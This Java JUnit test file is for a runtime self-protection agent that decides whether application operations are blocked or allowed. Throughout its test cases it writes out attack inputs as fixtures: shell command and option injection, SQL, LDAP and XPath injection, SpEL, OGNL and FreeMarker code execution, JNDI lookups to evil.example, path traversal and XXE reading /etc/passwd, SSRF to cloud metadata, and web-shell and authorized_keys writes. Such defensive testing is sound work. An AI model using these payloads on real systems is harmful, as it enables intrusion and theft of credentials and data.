package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.assign;
import static io.ohmyrasp.agent.core.Seen.connect;
import static io.ohmyrasp.agent.core.Seen.evaluate;
import static io.ohmyrasp.agent.core.Seen.load;
import static io.ohmyrasp.agent.core.Seen.query;
import static io.ohmyrasp.agent.core.Seen.read;
import static io.ohmyrasp.agent.core.Seen.sql;
import static io.ohmyrasp.agent.core.Seen.start;
import static io.ohmyrasp.agent.core.Seen.write;
import static org.junit.jupiter.api.Assertions.assertEquals;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;

class JudgeTest {

  @Nested
  @DisplayName("Who named the operation")
  class Named {
    // Each stack was taken from the real library on JDK 25.

    @Test
    void anExpressionLanguageThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.ProcessBuilder.start", "jdk java.lang.Runtime.exec",
          "!file org.springframework.expression.spel.support.ReflectiveMethodExecutor.execute",
          "!file org.springframework.expression.spel.ast.MethodReference.getValueInternal").isBlocked(Choice.START_PROGRAM);
      start("calc").through("jdk java.lang.ProcessBuilder.start", "!file ognl.OgnlRuntime.invokeMethodInsideSandbox",
          "!file ognl.OgnlRuntime.invokeMethod").serving().isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void anObjectStreamThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.Runtime.exec",
          "!file org.apache.commons.collections.functors.InvokerTransformer.transform",
          "!file org.apache.commons.collections.map.LazyMap.get", "!jdk java.io.ObjectInputStream.readObject").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void codeMadeWhileTheProgramRanIsStopped() {
      start("calc").through("jdk java.lang.Runtime.exec", "made Evil.<clinit>",
          "jdk com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.newTransformer").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void thePlatformsOwnDecoderThatStartsAProgramIsStopped() {
      start("calc").through("jdk java.lang.ProcessBuilder.start", "!jdk java.beans.Statement.invokeInternal",
          "!jdk java.beans.XMLDecoder.readObject", "!file weblogic.wsee.workarea.WorkContextXmlInputAdapter.readUTF").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void codeThatNamesTheCallMayMakeIt() {
      start("git", "status").through("jdk java.lang.ProcessBuilder.start", "file org.eclipse.jgit.util.FS.runProcess").isAllowed();
      // An old launcher that supports several platform versions looks the method up by its name, which it holds.
      start("javac").through("jdk java.lang.Runtime.exec", "file org.apache.tools.ant.taskdefs.launcher.Java13CommandLauncher.exec").isAllowed();
      // The name may be held by the code that called a helper for reflection.
      start("lsof").through("jdk java.lang.ProcessBuilder.start", "!file org.springframework.util.ReflectionUtils.invokeMethod",
          "file com.example.Launcher.run").isAllowed();
    }

    @Test
    void aFrameworkMayFindTheProgramsMethodByReflection() {
      start("ping", "-c", "1", "example.org").through("jdk java.lang.ProcessBuilder.start", "file com.example.PingController.ping",
          "!file org.springframework.web.method.support.InvocableHandlerMethod.doInvoke")
          .sends("query host", "example.org").writes("ping", "-c", "1").isAllowed();
    }

    @Test
    void readingIsNotWorthStoppingWhenOnlyTheOriginIsUnclear() {
      read("/opt/app/report.html").through("jdk java.io.FileInputStream.<init>", "!file ognl.OgnlRuntime.invokeMethod").isAllowed();
    }
  }

  @Nested
  @DisplayName("Commands")
  class Commands {

    @Test
    void theRequestMayNotChooseTheProgram() {
      start("id").sends("query cmd", "id").writes("cmd").isBlocked(Choice.START_PROGRAM);
      start("/bin/sh", "-c", "cat /etc/passwd").sends("form command", "cat /etc/passwd").writes("/bin/sh", "-c").isBlocked(Choice.START_PROGRAM);
      start("bash", "-c", "id").sends("body $", "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}").writes("bash", "-c")
          .isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void theRequestMayFillInAValue() {
      start("ping", "-c", "1", "8.8.8.8").sends("query host", "8.8.8.8").writes("ping", "-c", "1").isAllowed();
      start("sh", "-c", "convert '/data/in put.png' out.png").sends("form name", "in put.png").writes("sh", "-c", "convert '/data/", "' out.png").isAllowed();
      start("git", "log", "--author", "O'Brien; rm").sends("query author", "O'Brien; rm").writes("git", "log", "--author").isAllowed();
    }

    @Test
    void theRequestMayNotAddACommand() {
      start("sh", "-c", "ping -c 1 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("sh", "-c", "ping -c 1 ").isBlocked(Choice.COMMAND_GRAMMAR);
      start("sh", "-c", "convert '/data/a' ; id #' out.png").sends("form name", "a' ; id #").writes("sh", "-c", "convert '/data/", "' out.png")
          .isBlocked(Choice.COMMAND_GRAMMAR);
      start("sh", "-c", "echo \"hello $(id)\"").sends("query name", "$(id)").writes("sh", "-c", "echo \"hello ", "\"").isBlocked(Choice.COMMAND_GRAMMAR);
      start("cmd.exe", "/c", "nslookup example.org & whoami").sends("query host", "example.org & whoami").writes("cmd.exe", "/c", "nslookup ")
          .isBlocked(Choice.COMMAND_GRAMMAR);
    }

    @Test
    void theRequestMayNotAddAnOptionThatRunsCode() {
      start("git", "ls-remote", "--upload-pack=touch /tmp/x").sends("query url", "--upload-pack=touch /tmp/x").writes("git", "ls-remote")
          .isBlocked(Choice.COMMAND_GRAMMAR);
      start("ssh", "-oProxyCommand=id").sends("query host", "-oProxyCommand=id").writes("ssh").isBlocked(Choice.COMMAND_GRAMMAR);
      start("git", "log", "--author", "-x").sends("query author", "-x").writes("git", "log", "--author").isAllowed();
    }

    @Test
    void theRequestMayNotWriteTheProgramOfAnInterpreter() {
      start("python3", "-c", "print(open('/etc/passwd').read())").sends("form code", "print(open('/etc/passwd').read())").writes("python3", "-c")
          .isBlocked(Choice.START_PROGRAM);
      start("python3", "-c", "render('monthly report')").sends("form title", "monthly report").writes("python3", "-c", "render('", "')").isAllowed();
    }

    @Test
    void aWordTheProgramWroteItselfDoesNotBelongToARequestThatRepeatsIt() {
      start("sh", "-c", "df -h").sends("query lang", "sh").writes("sh", "-c", "df -h").isAllowed();
      start("curl", "http://10.0.0.1/health").sends("header user-agent", "curl/8.5.0").isAllowed();
    }

    @Test
    void aProgramFromTheConfigurationIsNobodysBusiness() {
      start("/opt/tools/scan").isAllowed();
      start("/opt/tools/scan").sends("query id", "7").isAllowed();
    }

    @Test
    void anObjectStreamMayNotChooseAProgramThroughAHelperOfTheProgram() {
      start("calc").through("jdk java.lang.Runtime.exec", "file org.codehaus.groovy.runtime.ProcessGroovyMethods.execute",
          "!file org.codehaus.groovy.runtime.MethodClosure.doCall").interprets(Content.Kind.OBJECTS, null).isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void peopleWhoAreLetInMayUseAScriptConsole() {
      Seen console = start("id").through("jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run")
          .interprets(Content.Kind.SCRIPT, "Runtime.runtime.exec('id')").sends("form script", "Runtime.runtime.exec('id')");
      console.isBlocked(Choice.START_PROGRAM);
      console.as("admin").isRecorded(Choice.START_PROGRAM);
    }

    @Test
    void theProductsOwnScriptsMayStartPrograms() {
      start("id").through("jdk java.lang.Runtime.exec", "!file org.codehaus.groovy.reflection.CachedMethod.invoke", "made Script1.run")
          .interprets(Content.Kind.SCRIPT, "Runtime.runtime.exec('id')").sends("query page", "2").isRecorded(Choice.START_PROGRAM);
    }
  }

  @Nested
  @DisplayName("Queries")
  class Queries {

    @Test
    void aValueMayNotLeaveItsPlace() {
      sql("SELECT * FROM users WHERE name = 'x' OR '1'='1'").sends("form name", "x' OR '1'='1").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE id = 1 UNION SELECT password FROM admin").sends("query id", "1 UNION SELECT password FROM admin")
          .isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE id = 1 AND sleep(5)").sends("query id", "1 AND sleep(5)").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM users WHERE name = 'admin'-- ' AND password = 'x'").sends("form user", "admin'-- ").isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM t ORDER BY (CASE WHEN 1=1 THEN id ELSE name END)").sends("query sort", "(CASE WHEN 1=1 THEN id ELSE name END)")
          .isBlocked(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM t WHERE id = updatexml(1,concat(0x7e,user()),1)").sends("query id", "updatexml(1,concat(0x7e,user()),1)")
          .isBlocked(Choice.QUERY_GRAMMAR);
    }

    @Test
    void ordinaryValuesAreValues() {
      sql("SELECT * FROM t WHERE title LIKE '%union select or 1=1%'").sends("query q", "union select or 1=1").isAllowed();
      sql("SELECT * FROM t WHERE name = 'O''Brien'").sends("form name", "O'Brien").isAllowed();
      sql("SELECT * FROM t WHERE id IN (3,5,8)").sends("query ids", "3,5,8").isAllowed();
      sql("SELECT * FROM t WHERE id IN ('a','b')").sends("query ids", "'a','b'").isAllowed();
      sql("SELECT * FROM t ORDER BY create_time desc, id asc").sends("query order", "create_time desc, id asc").isAllowed();
      sql("SELECT a.id, b.name FROM t a").sends("query fields", "a.id, b.name").isAllowed();
      sql("SELECT * FROM t WHERE a = 1 AND b = 2").sends("query logic", "AND").isAllowed();
      sql("SELECT * FROM t WHERE d > 2024-01-01").sends("query from", "2024-01-01").isAllowed();
    }

    @Test
    void whatTheProgramWroteStaysTheProgramsOwn() {
      sql("SELECT * FROM t WHERE a LIKE '%order by%' order by id").sends("query q", "order by").writes(" order by id").isAllowed();
    }

    @Test
    void otherQueryLanguagesFollowTheSameRule() {
      query(Language.LDAP, "(&(uid=*)(uid=*))(|(uid=*)(userPassword=x))").sends("form user", "*)(uid=*))(|(uid=*").isBlocked(Choice.QUERY_GRAMMAR);
      query(Language.LDAP, "(&(cn=AT&T Research)(objectClass=person))").sends("query name", "AT&T Research").isAllowed();
      query(Language.XPATH, "//user[name='x' or '1'='1']/id").sends("form name", "x' or '1'='1").isBlocked(Choice.QUERY_GRAMMAR);
      query(Language.XPATH, "//user[name='Kim or Lee']/id").sends("form name", "Kim or Lee").isAllowed();
    }
  }

  @Nested
  @DisplayName("Code")
  class Code {

    @Test
    void theRequestMayNotWriteAProgram() {
      evaluate("T(java.lang.Runtime).getRuntime().exec('id')").sends("header routing-expression", "T(java.lang.Runtime).getRuntime().exec('id')")
          .isBlocked(Choice.WRITE_CODE);
      evaluate("%{(#a=@java.lang.Runtime@getRuntime())}").sends("header content-type", "%{(#a=@java.lang.Runtime@getRuntime())}")
          .isBlocked(Choice.WRITE_CODE);
      evaluate("new java.net.URL('http://x').text").sends("form script", "new java.net.URL('http://x').text").isBlocked(Choice.WRITE_CODE);
    }

    @Test
    void theRequestMayNameAPropertyOrCompareOne() {
      evaluate("user.address[0].city").sends("form user.address[0].city", "x").sends("name", "user.address[0].city").isAllowed();
      evaluate("age >= 18 && city == 'Paris (France)'").sends("query filter", "age >= 18 && city == 'Paris (France)'").isAllowed();
      evaluate("hasRole('admin') && #id == 7").sends("query id", "7").isAllowed();
    }

    @Test
    void codeMayNotComeFromWhereTheRequestSays() {
      load("ldap://evil.example/x").sends("header user-agent", "${jndi:ldap://evil.example/x}").isBlocked(Choice.LOAD_CODE);
      load("ldap://evil.example/x").sends("header user-agent", "${jndi:${lower:l}dap://evil.example/x}").isBlocked(Choice.LOAD_CODE);
      load("http://evil.example/x.xml").interprets(Content.Kind.OBJECTS, "http://evil.example/x.xml").isBlocked(Choice.LOAD_CODE);
      load("ldap://directory.corp/ou=people").writes("ldap://directory.corp/").serving().isAllowed();
      load("java:comp/env/jdbc/main").sends("query q", "java:comp/env/jdbc/main").isAllowed();
    }
  }

  @Nested
  @DisplayName("Files")
  class Files {

    @Test
    void theRequestMayNotLeaveTheDirectory() {
      read("/data/files/../../etc/passwd").sends("query name", "../../etc/passwd").writes("/data/files/").isBlocked(Choice.READ_ELSEWHERE);
      read("/etc/passwd").sends("query name", "../../../etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("/etc/passwd").sends("query file", "/etc/passwd").isBlocked(Choice.READ_PRIVATE);
      write("/srv/out/../../home/app/.profile2").interprets(Content.Kind.ARCHIVE, "../../home/app/.profile2").writes("/srv/out/")
          .isBlocked(Choice.WRITE_ELSEWHERE);
    }

    @Test
    void aDocumentMayIncludeItsNeighboursButNotTheSystemsFiles() {
      read("/data/wsdl/orders/../common/types.xsd").interprets(Content.Kind.DOCUMENT, "<import schemaLocation='../common/types.xsd'/>").isAllowed();
      read("/etc/passwd").interprets(Content.Kind.DOCUMENT, "<!ENTITY x SYSTEM 'file:///etc/passwd'>").isBlocked(Choice.READ_PRIVATE);
    }

    @Test
    void theRequestMayNameAFileInTheDirectory() {
      read("/data/files/2024/report..final.pdf").sends("path", "2024/report..final.pdf").writes("/data/files/").isAllowed();
      read("/data/files/a/../b.pdf").sends("query name", "a/../b.pdf").writes("/data/files/").isAllowed();
      read("/data/upload/2024/a.pdf").sends("query path", "/data/upload/2024/a.pdf").isAllowed();
      write("/data/upload/holiday.png").sends("filename", "holiday.png").isAllowed();
    }

    @Test
    void theRequestMayNotWriteAFileThatTheServerRuns() {
      write("/srv/webapps/shop/upload/3f2a.jsp").sends("filename", "shell.jsp").isBlocked(Choice.WRITE_RUNNABLE);
      write("/home/app/.ssh/authorized_keys").sends("query path", "/home/app/.ssh/authorized_keys").isBlocked(Choice.WRITE_RUNNABLE);
      write("/srv/webapps/shop/work/page_1.jsp").sends("query id", "1").writes("/work/page_", ".jsp").isAllowed();
    }
  }

  @Nested
  @DisplayName("Connections")
  class Connections {

    @Test
    void theRequestMayNotSendTheServerToItself() {
      connect("http://127.0.0.1:8080/admin").sends("query url", "http://127.0.0.1:8080/admin").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://169.254.169.254/latest/meta-data/").sends("query url", "http://169.254.169.254/latest/meta-data/").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://2130706433/").sends("query url", "http://2130706433/").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://[::ffff:127.0.0.1]/").sends("query url", "http://[::ffff:127.0.0.1]/").isBlocked(Choice.CONNECT_INSIDE);
      connect("http://rebind.example/", "127.0.0.1").sends("query url", "http://rebind.example/").isBlocked(Choice.CONNECT_INSIDE);
      connect("file:///etc/passwd").sends("query url", "file:///etc/passwd").isBlocked(Choice.CONNECT_INSIDE);
    }

    @Test
    void theRequestMayNameAPageElsewhere() {
      connect("https://example.org/logo.png").sends("query image", "https://example.org/logo.png").isAllowed();
      connect("http://127.0.0.1:9200/orders/_search").sends("query index", "orders").writes("http://127.0.0.1:9200/").isAllowed();
      connect("http://user-service/api/1", "10.2.3.4").sends("query app", "user-service").isAllowed();
    }
  }

  @Nested
  @DisplayName("Settings")
  class Settings {

    @Test
    void theRequestMayNotReachTheFramework() {
      assign("class.module.classLoader.resources.context.parent.pipeline.first.pattern")
          .sends("name", "class.module.classLoader.resources.context.parent.pipeline.first.pattern").isBlocked(Choice.CHANGE_SETTINGS);
      assign("user.class").sends("name", "user.class").isAllowed();
      assign("order.items[3].classification").sends("name", "order.items[3].classification").isAllowed();
    }
  }

  @Test
  void anExplanationSaysWhoDecidedWhat() {
    assertEquals("The request (query host) decided the grammar of a command, or an option that runs code, with \"8.8.8.8; id\" in "
            + "\"ping -c 1 8.8.8.8; id\". Blocked.",
        start("sh", "-c", "ping -c 1 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("sh", "-c", "ping -c 1 ").judged().explain());
  }
}
